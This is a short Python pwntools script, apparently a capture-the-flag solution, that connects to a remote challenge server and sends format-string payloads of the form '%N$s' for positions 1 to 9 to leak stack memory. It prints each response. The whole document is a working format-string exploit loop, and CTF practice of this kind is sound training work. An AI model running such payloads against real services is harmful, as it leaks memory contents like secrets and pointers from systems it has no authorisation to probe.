from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25192

for n in range(1,10):

    s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

    msg = f'%{n}$s'.encode() # '%N$s' -> Its a positional argument, we choose the position that we want
    s.sendline(msg)
    resposta = s.recvall()

    print(n, resposta)